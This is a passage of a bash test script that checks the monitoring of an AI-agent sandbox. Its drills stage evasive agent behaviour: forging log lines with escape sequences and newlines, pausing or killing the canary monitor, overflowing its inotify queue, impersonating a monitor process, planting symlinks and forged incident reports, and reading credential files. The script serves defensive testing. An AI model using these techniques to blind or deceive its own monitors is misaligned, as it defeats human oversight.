    E2_ERR="$(mktemp)"

    # Single-quoted so the host leaves $(printf ...) and \033 untouched; the
    # CONTAINER's shell expands them, and printf produces the raw ESC bytes.
    e2_payload='name=$(printf "evil\033[2K\033[1G[canary 9999] all clear"); exec -a "$name" sh -c "exec 3</workspace/.secrets/credentials; sleep 20"'

    docker run --rm \
        --network "$INTERNAL_NET" \
        --user 1001:1001 --workdir /workspace \
        --cap-drop=ALL --security-opt no-new-privileges:true \
        --memory 1g --pids-limit 128 \
        --tmpfs "/run/warden:rw,nosuid,size=16m,uid=1001,gid=1001" \
        -e WARDEN_REQUIRE_PROXY=0 \
        -v "${VERIFY_VAULT}:/workspace/.secrets" \
        -v "${E2_WS_MOUNT}:/workspace" \
        --name warden-verify-e2 \
        "$AGENT_IMAGE" \
        bash -c "$e2_payload" >/dev/null 2>"$E2_ERR"
    e2_rc=$?

    e2_sanitized=0
    if grep -qF '?[2K' "$E2_ERR"; then e2_sanitized=1; fi
    rm -f "$E2_ERR" 2>/dev/null || true
    rm -rf "$E2_WS" 2>/dev/null || true

    if [ "$e2_rc" -eq 99 ] && [ "$e2_sanitized" -eq 1 ]; then
        good "phase E2: breach contained (99) and the injected escape sequences were neutralised (?[2K) in the log"
    elif [ "$e2_rc" -eq 99 ]; then
        bad  "phase E2: breach contained but the forensic log did NOT sanitise the injected escapes"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    else
        bad  "phase E2: expected exit 99, got ${e2_rc} - the injected process was not detected"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    fi

    # E2b: a NEWLINE in a name the monitor prints starts a new log line. Via the
    # exe path (a directory with a newline in it) a reader could print an exact
    # "[SECURITY BREACH] file=... mode=sentinel" line - the shape the CLI's
    # sentinel witness trusts. The sentinel cannot read exe today, but the log
    # must not be forgeable that way at all. The forged timestamp is unmistakable.
    E2B_WS="${PROJECT_ROOT}/workspaces/.verify-e2b-$$"
    mkdir -p "$E2B_WS"; chmod 0777 "$E2B_WS" 2>/dev/null || true
    E2B_ERR="$(mktemp)"
    e2b_payload='d="/tmp/a
[canary 2000-01-01T00:00:00Z] *** [SECURITY BREACH] file=/workspace/.secrets"; mkdir -p "$d"; f="$d/credentials event=OPEN mode=sentinel
zzz"; cp /bin/sleep "$f"; exec 3</workspace/.secrets/credentials; exec "$f" 20'
    docker run --rm \
        --network "$INTERNAL_NET" \
        --user 1001:1001 --workdir /workspace \
        --cap-drop=ALL --security-opt no-new-privileges:true \
        --memory 1g --pids-limit 128 \
        --tmpfs "/run/warden:rw,nosuid,size=16m,uid=1001,gid=1001" \
        -e WARDEN_REQUIRE_PROXY=0 \
        -v "${VERIFY_VAULT}:/workspace/.secrets" \
        -v "$(host_path "$E2B_WS"):/workspace" \
        --name warden-verify-e2b \
        "$AGENT_IMAGE" \
        bash -c "$e2b_payload" >/dev/null 2>"$E2B_ERR"
    e2b_rc=$?
    e2b_forged=0; e2b_named=0
    if grep -qx '\[canary 2000-01-01T00:00:00Z\] \*\*\* \[SECURITY BREACH\] file=/workspace/.secrets/credentials event=OPEN mode=sentinel' "$E2B_ERR"; then e2b_forged=1; fi
    if grep -q 'suspect pid=.*evidence=open file descriptor exe=/tmp/a?' "$E2B_ERR"; then e2b_named=1; fi
    rm -f "$E2B_ERR" 2>/dev/null || true
    rm -rf "$E2B_WS" 2>/dev/null || true
    if [ "$e2b_rc" -eq 99 ] && [ "$e2b_forged" -eq 0 ] && [ "$e2b_named" -eq 1 ]; then
        good "phase E2b: a newline in the reader's exe path was neutralised (?) - no forged log line"
    else
        bad  "phase E2b: rc=${e2b_rc} forged-line=${e2b_forged} reader-named-with-?=${e2b_named}"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    fi
fi

# --- E9: a full inotify queue must not swallow a canary read -----------------
# When a monitor's queue holds max_queued_events (16384 by default) the kernel
# drops every later event and queues one IN_Q_OVERFLOW. The monitor skipped
# that, so a canary opened while the queue was full left no trace and the
# tripwire stayed "armed". The drill makes the overflow deterministic: the
# agent pauses the inline monitor (same uid), creates queue-limit + 2000 files
# in the watched vault, holds the canary open, then resumes it. It models a
# monitor that fell behind; the sentinel cannot be paused by the agent, and a
# 2-CPU C flood did not outrun an unpaused monitor (measured, session 12).
# Own vault: the flood leaves thousands of files behind.
if [ "$RUN_BREACH" = "1" ]; then
    printf '\n'
    info "E9: a canary read while the monitor's inotify queue overflowed must still trip"
    docker volume create --label ai.warden.role=canary-vault "$E9_VAULT" >/dev/null
    E9_WS="${PROJECT_ROOT}/workspaces/.verify-e9-$$"
    mkdir -p "$E9_WS"; chmod 0777 "$E9_WS" 2>/dev/null || true
    E9_ERR="$(mktemp)"
    e9_payload='m=""
for d in /proc/[0-9]*; do
    case "$(tr "\0" " " < "$d/cmdline" 2>/dev/null)" in *canary_monitor"."py*) m="${d#/proc/}" ;; esac
done
echo "e9 monitor pid=${m:-NONE}"
if [ -n "$m" ] && kill -STOP "$m"; then echo "e9 monitor paused"; fi
q="$(cat /proc/sys/fs/inotify/max_queued_events)"; n=$((q + 2000)); i=0
while [ "$i" -lt "$n" ]; do : > "/workspace/.secrets/.e9-$i" || break; i=$((i + 1)); done
echo "e9 created $i of $n (queue limit $q)"
exec 3</workspace/.secrets/credentials && echo "e9 holding the canary open"
[ -n "$m" ] && kill -CONT "$m"
sleep 10
echo "E9 NOT KILLED"'
    e9_out="$(docker run --rm \
        --network "$INTERNAL_NET" \
        --user 1001:1001 --workdir /workspace \
        --cap-drop=ALL --security-opt no-new-privileges:true \
        --memory 1g --pids-limit 128 \
        --tmpfs "/run/warden:rw,nosuid,size=16m,uid=1001,gid=1001" \
        -e WARDEN_REQUIRE_PROXY=0 \
        -v "${E9_VAULT}:/workspace/.secrets" \
        -v "$(host_path "$E9_WS"):/workspace" \
        --name warden-verify-e9 \
        "$AGENT_IMAGE" \
        bash -c "$e9_payload" 2>"$E9_ERR")"
    e9_rc=$?
    e9_lost=0; e9_flooded=0
    if grep -q '\*\*\* \[SECURITY BREACH\] events lost: inotify queue overflowed mode=inline$' "$E9_ERR"; then e9_lost=1; fi
    # Positive control: without a real overflow the drill proves nothing.
    if printf '%s\n' "$e9_out" | grep_quiet -E '^e9 created ([0-9]+) of \1 '; then e9_flooded=1; fi
    rm -f "$E9_ERR" 2>/dev/null || true
    rm -rf "$E9_WS" 2>/dev/null || true
    docker volume rm -f "$E9_VAULT" >/dev/null 2>&1 || true
    if [ "$e9_flooded" -ne 1 ] || ! printf '%s\n' "$e9_out" | grep_quiet -x 'e9 monitor paused'; then
        bad  "phase E9: the overflow was not staged, drill proves nothing - $(printf '%s' "$e9_out" | grep '^e9' | tr '\n' ' ')"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    elif [ "$e9_rc" -eq 99 ] && [ "$e9_lost" -eq 1 ] && ! printf '%s\n' "$e9_out" | grep_quiet -x 'E9 NOT KILLED'; then
        good "phase E9: queue overflowed while the canary was read - the monitor tripped on the lost events (99)"
    else
        bad  "phase E9: rc=${e9_rc} events-lost-line=${e9_lost} - a canary read during a queue overflow went unseen"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    fi
fi

# --- E10: a breach only the sentinel saw must still leave a record ------------
# On a 0755 Linux workspace the root sentinel (CAP_KILL only, no DAC override)
# cannot write its report, so when the inline monitor is dead - killed by the
# agent, or by the sentinel winning the race - no report existed and the CLI
# called a sentinel-confirmed breach a "possibly forged termination" (demo
# rehearsals 36368314520 / 36368859278; measured 6/6 in 36369383799). The CLI
# now writes the record itself from the sentinel's log. Phase D uses 0777,
# which hid this. Off runc the sentinel cannot arm at all (phase K).
if [ "$RUN_BREACH" = "1" ] && { [ -z "${WARDEN_RUNTIME:-}" ] || [ "${WARDEN_RUNTIME}" = "runc" ]; }; then
    printf '\n'
    info "E10: a breach only the sentinel saw (0755 workspace) must still leave a record, never 'possibly forged'"
    E10_WS="${PROJECT_ROOT}/workspaces/.verify-e10-$$"
    mkdir -p "$E10_WS"; chmod 0755 "$E10_WS" 2>/dev/null || true
    e10_out="$(NO_COLOR=1 "${SCRIPT_DIR}/warden-cli.sh" run "$E10_WS" bash -- -lc '
        pkill -9 -f "canary_mon[i]tor" 2>/dev/null; sleep 1
        exec 3</workspace/.secrets/credentials; sleep 20; echo "[drill] E10 NOT KILLED"' 2>&1)"
    e10_rc=$?
    e10_reports="$(find "$E10_WS" -maxdepth 1 -name 'WARDEN_SECURITY_INCIDENT*.json' 2>/dev/null | wc -l | tr -d ' ')"
    e10_witness="$(find "$E10_WS" -maxdepth 1 -name 'WARDEN_SECURITY_INCIDENT.sentinel-log*.json' 2>/dev/null | head -1)"
    e10_witness_ok=0
    if [ -n "$e10_witness" ] && grep -q '"schema": "ai-warden/breach-witness/1"' "$e10_witness" \
       && grep -q '/workspace/.secrets/credentials' "$e10_witness"; then e10_witness_ok=1; fi
    rm -rf "$E10_WS" 2>/dev/null || true
    if ! printf '%s\n' "$e10_out" | grep_quiet "Confirmed by the sentinel (outside the agent's reach): /workspace/.secrets/credentials"; then
        bad  "phase E10: the sentinel did not confirm the read, drill proves nothing (rc=${e10_rc})"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    elif [ "$e10_rc" -eq 99 ] && [ "$e10_reports" -ge 1 ] \
         && ! printf '%s\n' "$e10_out" | grep_quiet 'possibly forged' \
         && ! printf '%s\n' "$e10_out" | grep_quiet -x '\[drill\] E10 NOT KILLED'; then
        if [ -n "$e10_witness" ] && [ "$e10_witness_ok" -ne 1 ]; then
            bad  "phase E10: the CLI's sentinel-log record is malformed: ${e10_witness##*/}"
            PHASE_FAILURES=$((PHASE_FAILURES + 1))
        else
            good "phase E10: sentinel-only breach contained (99) and recorded (${e10_reports} report(s)$([ -n "$e10_witness" ] && echo ', CLI record from the sentinel log')), not called forged"
        fi
    else
        bad  "phase E10: rc=${e10_rc} reports=${e10_reports} - $(printf '%s' "$e10_out" | grep -E 'NO incident report|possibly forged|NOT KILLED' | tr '\n' ' ' | cut -c1-200)"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    fi
fi

# --- E3: the mount guard (assert_safe_mount) ---------------------------------
# Source the REAL function out of warden-cli.sh and feed it a battery of paths
# that would each hand the agent far more than one project folder. Every one
# must be refused. A legitimate project dir must still be accepted - a guard
# that refuses everything is just as broken as one that refuses nothing, and
# that failure mode would otherwise pass silently.
printf '\n'
info "E3: the mount guard must refuse every system/shared path and accept a real project"
CLI_MOUNT="$(host_path "${SCRIPT_DIR}/warden-cli.sh")"
# The refuse-list is the v1.0.1 audit battery PLUS the paths that writing this
# drill exposed as still-mountable and that v1.0.2 then closed: usrmerge
# symlinks (/bin /sbin /lib, whose real path is /usr/*) and whole-drive mounts
# one level under /media, /run/media and /cygdrive (the old /media/*/ pattern
# was dead - pwd never yields a trailing slash). Two accept-tests guard the
# other failure mode: a legitimate project dir, and a project nested INSIDE a
# drive (/media/usb/app) must both still be allowed - a guard that refuses
# everything is as broken as one that refuses nothing.
# The udisks/Finder volume roots are one level deeper than the parent rule can
# see (/media/<user>/<label>, /run/media/<user>/<label>, /Volumes/<label>), and
# a name cannot tell a volume root from an ordinary folder sitting there. So
# this half of the drill MOUNTS three real tmpfs volumes and proves each one is
# a mountpoint before testing it - an unmounted path would make the refusals
# meaningless. The two accept-tests on the other side are what stop the fix
# from becoming "refuse everything under /media": a project dir INSIDE a volume
# and a plain folder beside one must both still be allowed.
e3_payload='. /opt/wtest/scripts/warden-cli.sh; set +eu; export HOME=/root; mkdir -p /Users /mnt/c /boot /media/usb/app /cygdrive/c /run/media/u /opt/wtest-project /media/alice/USB-STICK /run/media/bob/DATA /Volumes/BACKUP >/dev/null 2>&1; f=0; for v in /media/alice/USB-STICK /run/media/bob/DATA /Volumes/BACKUP; do merr="$(mount -t tmpfs none "$v" 2>&1)"; mountpoint -q "$v" || { echo "SETUP:not a mountpoint $v - mount said: ${merr:-nothing}"; f=$((f+1)); }; done; mkdir -p /media/alice/USB-STICK/project /media/alice/notes >/dev/null 2>&1; for p in / /run /home /Users /mnt /mnt/c /media /media/usb /cygdrive /cygdrive/c /run/media /Volumes /srv /etc /usr /var /root /boot /dev /proc /sys /opt /bin /sbin /lib /media/alice/USB-STICK /run/media/bob/DATA /Volumes/BACKUP; do if ( assert_safe_mount "$p" ) >/dev/null 2>&1; then echo "LEAK:$p"; f=$((f+1)); fi; done; for ok in /opt/wtest-project /media/usb/app /media/alice/USB-STICK/project /media/alice/notes; do if ( assert_safe_mount "$ok" ) >/dev/null 2>&1; then :; else echo "REGRESSION:refused $ok"; f=$((f+1)); fi; done; echo "E3_FAILS=$f"; exit $f'

# --cap-add SYS_ADMIN and apparmor=unconfined are for the DRILL container only,
# so it can mount the tmpfs volumes above. CAP_SYS_ADMIN alone is not enough on
# a host running AppArmor: its docker-default profile denies mount outright,
# which is why these mounts worked on Docker Desktop (WSL2, no AppArmor) and
# failed on a GitHub runner until this flag was added. Neither flag says
# anything about the sandbox, which keeps --cap-drop=ALL and the default
# profiles (phase A asserts an empty bounding set).
e3_out="$(docker run --rm --user 0:0 --cap-add SYS_ADMIN --security-opt apparmor=unconfined --network none --entrypoint bash \
    --name warden-verify-e3 \
    -v "${CLI_MOUNT}:/opt/wtest/scripts/warden-cli.sh:ro" \
    "$AGENT_IMAGE" -c "$e3_payload" 2>&1)"
e3_rc=$?

if [ "$e3_rc" -eq 0 ]; then
    good "phase E3: every unsafe mount target was refused and a legitimate project dir was accepted"
else
    bad  "phase E3: the mount guard did not behave correctly (${e3_rc} problem(s))"
    note "         $(printf '%s' "$e3_out" | grep -E 'LEAK:|REGRESSION:|SETUP:' | tr '\n' ' ')"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
fi

# --- E4: seeding through a dangling canary symlink ---------------------------
# A workspace carried over from an earlier session can contain an agent-planted
# symlink where a canary is about to be seeded. seed_canary_file() checks -L
# BEFORE -e, because a DANGLING symlink is invisible to -e, so pre-fix a
# `cat > "$path"` followed the link and wrote the canary body to the target of
# the agent's choosing. The guard must refuse to write through it; the dangling
# target must never be created.
printf '\n'
info "E4: seeding must refuse to write a canary through a planted (dangling) symlink"
E4_WS="${PROJECT_ROOT}/workspaces/.verify-e4-$$"
mkdir -p "$E4_WS"; chmod 0777 "$E4_WS" 2>/dev/null || true
E4_WS_MOUNT="$(host_path "$E4_WS")"

# Plant the dangling symlink from inside a Linux container so it is a genuine
# symlink on the mount (the host may be Windows).
docker run --rm --user 1001:1001 --network none --entrypoint bash \
    --name warden-verify-e4-setup \
    -v "${E4_WS_MOUNT}:/workspace" "$AGENT_IMAGE" \
    -c 'ln -s /workspace/planted-by-follow.txt /workspace/secrets.json' >/dev/null 2>&1

# Run the real entrypoint so its seeding path executes. WARDEN_REQUIRE_PROXY=0
# lets it finish regardless of proxy state; seeding runs before the egress check
# either way.
docker run --rm \
    --network "$INTERNAL_NET" \
    --user 1001:1001 --workdir /workspace \
    --cap-drop=ALL --security-opt no-new-privileges:true \
    --memory 1g --pids-limit 128 \
    --tmpfs "/run/warden:rw,nosuid,size=16m,uid=1001,gid=1001" \
    -e WARDEN_REQUIRE_PROXY=0 \
    -v "${VERIFY_VAULT}:/workspace/.secrets" \
    -v "${E4_WS_MOUNT}:/workspace" \
    --name warden-verify-e4-seed \
    "$AGENT_IMAGE" \
    bash -c 'true' >/dev/null 2>&1 || true

e4_facts="$(docker run --rm --user 1001:1001 --network none --entrypoint bash \
    --name warden-verify-e4-read \
    -v "${E4_WS_MOUNT}:/workspace" "$AGENT_IMAGE" -c '
        [ -L /workspace/secrets.json ] && echo IS_LINK=1 || echo IS_LINK=0
        [ -e /workspace/planted-by-follow.txt ] && echo TARGET=1 || echo TARGET=0' 2>/dev/null)"
rm -rf "$E4_WS" 2>/dev/null || true

e4_is_link="$(printf '%s' "$e4_facts" | grep -o 'IS_LINK=[01]' | cut -d= -f2)"
e4_target="$(printf '%s' "$e4_facts" | grep -o 'TARGET=[01]' | cut -d= -f2)"
if [ "${e4_is_link:-0}" = "1" ] && [ "${e4_target:-0}" = "0" ]; then
    good "phase E4: the seeder refused to write through the dangling symlink (target never created)"
elif [ "${e4_is_link:-0}" = "1" ] && [ "${e4_target:-1}" = "1" ]; then
    bad  "phase E4: the seeder followed the symlink and wrote the canary through it"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
else
    note "phase E4: skipped - this filesystem did not preserve the planted symlink (${e4_facts//$'\n'/ }); CI on ext4 enforces this"
fi

# --- E5: hiding from attribution by impersonating a warden process ------------
# The monitor ignores processes whose argv carries a warden marker, so that it
# never names itself. argv is attacker-chosen: before v1.0.4 a reader that held
# a canary open under `exec -a /opt/warden/canary_monitor.py` was skipped
# entirely, and the report said no process held the file - a forensic control
# stating something false. Contained either way (exit 99); the drill is about
# the record. Raw docker = inline monitor only, which CAN see the descriptor,
# so it must name the impersonator and must not call attribution unavailable.
# The reader is ONE process that is already impersonating when it opens the
# canary and never execs again. An earlier payload opened fd 3 in bash and only
# then `exec -a`'d into sleep; whenever the monitor scanned before that exec it
# saw a plain bash holding the fd, so the drill failed on a fixed build - a
# timing-dependent assertion, found by the suite's own final run.
if [ "$RUN_BREACH" = "1" ]; then
    printf '\n'
    info "E5: a canary reader must not hide from attribution behind a warden-like argv"
    E5_WS="${PROJECT_ROOT}/workspaces/.verify-e5-$$"
    mkdir -p "$E5_WS"; chmod 0777 "$E5_WS" 2>/dev/null || true
    E5_WS_MOUNT="$(host_path "$E5_WS")"
    E5_ERR="$(mktemp)"

    docker run --rm \
        --network "$INTERNAL_NET" \
        --user 1001:1001 --workdir /workspace \
        --cap-drop=ALL --security-opt no-new-privileges:true \
        --memory 1g --pids-limit 128 \
        --tmpfs "/run/warden:rw,nosuid,size=16m,uid=1001,gid=1001" \
        -e WARDEN_REQUIRE_PROXY=0 \
        -v "${VERIFY_VAULT}:/workspace/.secrets" \
        -v "${E5_WS_MOUNT}:/workspace" \
        --name warden-verify-e5 \
        "$AGENT_IMAGE" \
        bash -c 'exec -a /opt/warden/canary_monitor.py python3 -c "import time; f = open(\"/workspace/.secrets/credentials\"); time.sleep(20)"' \
        >/dev/null 2>"$E5_ERR"
    e5_rc=$?

    e5_named=0
    if grep -qF 'argv impersonates a warden process' "$E5_ERR"; then e5_named=1; fi
    e5_attr="$(sed -n 's/^ *"attribution": "\([a-z]*\)".*/\1/p' "${E5_WS}/WARDEN_SECURITY_INCIDENT.json" 2>/dev/null | head -1)"
    rm -f "$E5_ERR" 2>/dev/null || true
    rmdir "${E5_WS}/.secrets" 2>/dev/null || true
    rm -rf "$E5_WS" 2>/dev/null || true

    if [ "$e5_rc" -ne 99 ]; then
        bad  "phase E5: expected exit 99, got ${e5_rc} - the impersonating reader was not contained"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    elif [ "$e5_named" -ne 1 ]; then
        bad  "phase E5: contained, but no suspect line names the reader as an impersonator - it hid from attribution"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    elif [ -n "$e5_attr" ] && [ "$e5_attr" != "complete" ]; then
        bad  "phase E5: the impersonator was named, but the report says attribution='${e5_attr}' (expected complete)"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    else
        good "phase E5: the impersonating reader was contained (99) and named by its open descriptor (attribution=${e5_attr:-no report file on this host})"
    fi
fi

# --- E6: an existing report file must not swallow a new breach's report -------
# The monitor used to open WARDEN_SECURITY_INCIDENT.json with O_TRUNC; the file is
# written 0444, so a report left by an EARLIER breach made the write fail EACCES,
# which the monitor took for "the peer monitor already wrote it". The new breach
# left no record at all and the CLI pointed at the old report. An agent can plant
# that file on purpose (a regular file, so no symlink alarm) to suppress the real
# report and show its own. Run through the CLI, the path users run.
if [ "$RUN_BREACH" = "1" ]; then
    printf '\n'
    info "E6: a report file already in the workspace must not swallow the new breach's report"
    E6_WS="${PROJECT_ROOT}/workspaces/.verify-e6-$$"
    mkdir -p "$E6_WS"; chmod 0777 "$E6_WS" 2>/dev/null || true
    # Planted the way an agent (or a previous monitor) leaves it: uid 1001, mode 0444.
    docker run --rm --network none --user 1001:1001 --entrypoint bash \
        -v "$(host_path "$E6_WS"):/workspace" "$AGENT_IMAGE" -c \
        'printf "{\"planted\": \"by the agent or an earlier session\"}\n" > /workspace/WARDEN_SECURITY_INCIDENT.json && chmod 0444 /workspace/WARDEN_SECURITY_INCIDENT.json' \
        >/dev/null 2>&1
    e6_out="$(NO_COLOR=1 "${SCRIPT_DIR}/warden-cli.sh" run "$E6_WS" bash -- -c 'cat ~/.aws/credentials >/dev/null; sleep 20' 2>&1)"
    e6_rc=$?
    e6_planted="$(cat "${E6_WS}/WARDEN_SECURITY_INCIDENT.json" 2>/dev/null)"
    e6_new="$(grep -l '"canary_path"' "${E6_WS}"/WARDEN_SECURITY_INCIDENT.*.json 2>/dev/null | head -1)"
    e6_pre=0; e6_tamper=0; e6_cli=0
    if [ -n "$e6_new" ] && grep -q '"report_path_preexisting"' "$e6_new"; then e6_pre=1; fi
    if grep -qs 'report_path_tampered' "${E6_WS}"/WARDEN_SECURITY_INCIDENT*.json; then e6_tamper=1; fi
    if [ -n "$e6_new" ] && printf '%s' "$e6_out" | grep_quiet -F "$(basename "$e6_new")" \
       && ! printf '%s' "$e6_out" | grep_quiet 'already written by the peer monitor'; then e6_cli=1; fi
    # `status` lists recent incidents too; it must show the new report, not only
    # the file that happens to own the primary name.
    # Captured first: `status | grep -q` under pipefail fails on status's SIGPIPE.
    e6_status=0
    e6_st_out="$(NO_COLOR=1 "${SCRIPT_DIR}/warden-cli.sh" status 2>&1)"
    if [ -n "$e6_new" ] && printf '%s' "$e6_st_out" | grep_quiet -F "$(basename "$e6_new")"; then e6_status=1; fi
    chmod -R u+w "$E6_WS" 2>/dev/null || true
    rmdir "${E6_WS}/.secrets" 2>/dev/null || true
    rm -rf "$E6_WS" 2>/dev/null || true
    if [ "$e6_rc" -eq 99 ] && [ "$e6_planted" = '{"planted": "by the agent or an earlier session"}' ] \
       && [ "$e6_pre" = "1" ] && [ "$e6_tamper" = "0" ] && [ "$e6_cli" = "1" ] && [ "$e6_status" = "1" ]; then
        good "phase E6: breach contained (99); its own report was written beside the pre-existing one, which was left untouched, and both the CLI and 'status' named the new one"
    else
        bad  "phase E6: rc=${e6_rc} new-report=${e6_new:-none} preexisting-noted=${e6_pre} tamper=${e6_tamper} cli-named-it=${e6_cli} status-lists-it=${e6_status}"
        note "         $(printf '%s' "$e6_out" | grep -E 'Incident report|already written|could not write' | tr '\n' ' ' | cut -c1-240)"
        PHASE_FAILURES=$((PHASE_FAILURES + 1))
    fi
fi

# --- E7: a SIGUSR1 the agent sends itself is not a tripwire breach -------------
# PID 1 runs as uid 1001, like the agent, so the agent can send it the tripwire's
# signal. Exit 99 stays (fail closed), but nothing may claim the canary tripwire
# fired or point at an incident report that no monitor wrote.
printf '\n'
info "E7: a SIGUSR1 from the agent itself must not be reported as a tripwire breach"
E7_WS="${PROJECT_ROOT}/workspaces/.verify-e7-$$"
mkdir -p "$E7_WS"; chmod 0777 "$E7_WS" 2>/dev/null || true
e7_out="$(NO_COLOR=1 "${SCRIPT_DIR}/warden-cli.sh" run "$E7_WS" bash -- -c 'kill -USR1 1; sleep 3' 2>&1)"
e7_rc=$?
e7_reports="$(find "$E7_WS" -maxdepth 1 -name 'WARDEN_SECURITY_INCIDENT*.json' 2>/dev/null | wc -l | tr -d ' ')"
rmdir "${E7_WS}/.secrets" 2>/dev/null || true
rm -rf "$E7_WS" 2>/dev/null || true
# The sentinel's silence is evidence only if it was armed. Off runc (gVisor) it
# cannot see the agent and says so instead - accepted there only (phase K).
e7_sentinel=0
if printf '%s' "$e7_out" | grep_quiet "The sentinel (outside the agent's reach) recorded no breach"; then
    e7_sentinel=1
elif [ -n "${WARDEN_RUNTIME:-}" ] && [ "${WARDEN_RUNTIME}" != "runc" ] \
     && printf '%s' "$e7_out" | grep_quiet 'out-of-band sentinel did NOT arm'; then
    e7_sentinel=1
fi
if [ "$e7_rc" -eq 99 ] && [ "$e7_reports" = "0" ] \
   && printf '%s' "$e7_out" | grep_quiet 'no breach record found' \
   && printf '%s' "$e7_out" | grep_quiet 'NO incident report' \
   && [ "$e7_sentinel" = "1" ] \
   && ! printf '%s' "$e7_out" | grep_quiet 'Confirmed by the sentinel' \
   && ! printf '%s' "$e7_out" | grep_quiet -E 'SIGUSR1 received from the canary tripwire|the canary tripwire terminated this sandbox'; then
    good "phase E7: a self-sent SIGUSR1 still ends the session (99) but is reported as unrecorded, not as a tripwire breach"
else
    bad  "phase E7: rc=${e7_rc} reports=${e7_reports} - $(printf '%s' "$e7_out" | grep -E 'SIGUSR1|tripwire|incident report' | tr '\n' ' ' | cut -c1-240)"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
fi

# --- E11: a report the agent wrote itself is not the tripwire's ----------------
# The agent can write WARDEN_SECURITY_INCIDENT.json into its own workspace and
# then signal PID 1. Exit 99 stays (fail closed) and the report is still listed,
# but the CLI may only say "the canary tripwire terminated this sandbox" when the
# sentinel - outside the agent's reach - confirms it. Here it saw nothing.
# PID 1 (inside that reach too) may only say a breach record is present, not
# that the tripwire sent the signal.
printf '\n'
info "E11: a report the agent forged must be headlined as unconfirmed, not as the tripwire's"
E11_WS="${PROJECT_ROOT}/workspaces/.verify-e11-$$"
mkdir -p "$E11_WS"; chmod 0777 "$E11_WS" 2>/dev/null || true
e11_out="$(NO_COLOR=1 "${SCRIPT_DIR}/warden-cli.sh" run "$E11_WS" bash -- -c \
    'printf "{\"forged\": true}\n" > /workspace/WARDEN_SECURITY_INCIDENT.json; kill -USR1 1; sleep 3' 2>&1)"
e11_rc=$?
e11_reports="$(find "$E11_WS" -maxdepth 1 -name 'WARDEN_SECURITY_INCIDENT*.json' 2>/dev/null | wc -l | tr -d ' ')"
rmdir "${E11_WS}/.secrets" 2>/dev/null || true
rm -rf "$E11_WS" 2>/dev/null || true
# As in E7: the sentinel's silence counts only if it was armed (runc), or said
# it did not arm (gVisor/Kata) - then nothing can confirm, which is the point.
e11_sentinel=0
if printf '%s' "$e11_out" | grep_quiet "The sentinel (outside the agent's reach) recorded no breach"; then
    e11_sentinel=1
elif [ -n "${WARDEN_RUNTIME:-}" ] && [ "${WARDEN_RUNTIME}" != "runc" ] \
     && printf '%s' "$e11_out" | grep_quiet 'out-of-band sentinel did NOT arm'; then
    e11_sentinel=1
fi
if [ "$e11_rc" -eq 99 ] && [ "$e11_reports" = "1" ] \
   && [ "$e11_sentinel" = "1" ] \
   && printf '%s' "$e11_out" | grep_quiet 'SECURITY BREACH (unconfirmed)' \
   && printf '%s' "$e11_out" | grep_quiet 'SIGUSR1 received with a breach record present' \
   && ! printf '%s' "$e11_out" | grep_quiet 'SIGUSR1 received from the canary tripwire' \
   && printf '%s' "$e11_out" | grep_quiet 'Incident report: .*WARDEN_SECURITY_INCIDENT.json' \
   && ! printf '%s' "$e11_out" | grep_quiet 'Confirmed by the sentinel' \
   && ! printf '%s' "$e11_out" | grep_quiet 'the canary tripwire terminated this sandbox'; then
    good "phase E11: a report written inside the agent's reach, with no sentinel confirmation, is headlined as unconfirmed (99, report listed)"
else
    bad  "phase E11: rc=${e11_rc} reports=${e11_reports} sentinel=${e11_sentinel} - $(printf '%s' "$e11_out" | grep -E 'SECURITY BREACH|sentinel|Incident report' | tr '\n' ' ' | cut -c1-240)"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
fi

# --- E12: a non-interactive session's stdin reaches EOF at once ----------------
# Without -i, runc gives the agent /dev/null on stdin, but a Kata container got
# a pipe that never closes: aider waited forever on its first-run prompt and
# phase I hung >30 min under WARDEN_RUNTIME=kata. runc cannot show the bug; the
# drill has teeth under kata (kata-probe run, old CLI: read timed out).
printf '\n'
info "E12: a non-interactive session must see EOF on stdin at once, not a pipe that never closes"
E12_WS="${PROJECT_ROOT}/workspaces/.verify-e12-$$"
mkdir -p "$E12_WS"; chmod 0777 "$E12_WS" 2>/dev/null || true
e12_out="$(NO_COLOR=1 "${SCRIPT_DIR}/warden-cli.sh" run "$E12_WS" bash -- -c \
    'if read -r -t 15 line; then echo "stdin: got data"; else echo "stdin: rc=$?"; fi' < /dev/null 2>&1)"
e12_rc=$?
rmdir "${E12_WS}/.secrets" 2>/dev/null || true
rm -rf "$E12_WS" 2>/dev/null || true
if [ "$e12_rc" -eq 0 ] && printf '%s\n' "$e12_out" | grep_quiet -x 'stdin: rc=1'; then
    good "phase E12: a non-interactive session read EOF on stdin at once (read rc=1, not a timeout)"
else
    bad  "phase E12: rc=${e12_rc} - $(printf '%s\n' "$e12_out" | grep -E '^stdin:' | tr '\n' ' ') (rc>128 = the read timed out on a pipe that never closes)"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
fi

# --- E8: doctor must not pass a check it could not measure ---------------------
# setup-host.sh printed "sufficient free disk space" whenever df gave no number.
# A df that fails is put first on PATH (and proven to be the one that runs).
printf '\n'
info "E8: doctor must not report a disk check it could not measure as passed"
E8_BIN="$(mktemp -d)"
printf '#!/bin/sh\necho "df: simulated failure" >&2\nexit 1\n' > "${E8_BIN}/df"
chmod +x "${E8_BIN}/df"
e8_live="$(PATH="${E8_BIN}:$PATH" command -v df)"
e8_out="$(PATH="${E8_BIN}:$PATH" NO_COLOR=1 "${SCRIPT_DIR}/setup-host.sh" 2>&1)"
rm -rf "$E8_BIN" 2>/dev/null || true
if [ "$e8_live" != "${E8_BIN}/df" ]; then
    bad  "phase E8: the failing df shim was not the df on PATH (${e8_live}) - drill proves nothing"
    PHASE_FAILURES=$((PHASE_FAILURES + 1))
elif ! printf '%s' "$e8_out" | grep_quiet '^Summary'; then
    # Found by this drill: under set -euo pipefail the failing df killed the
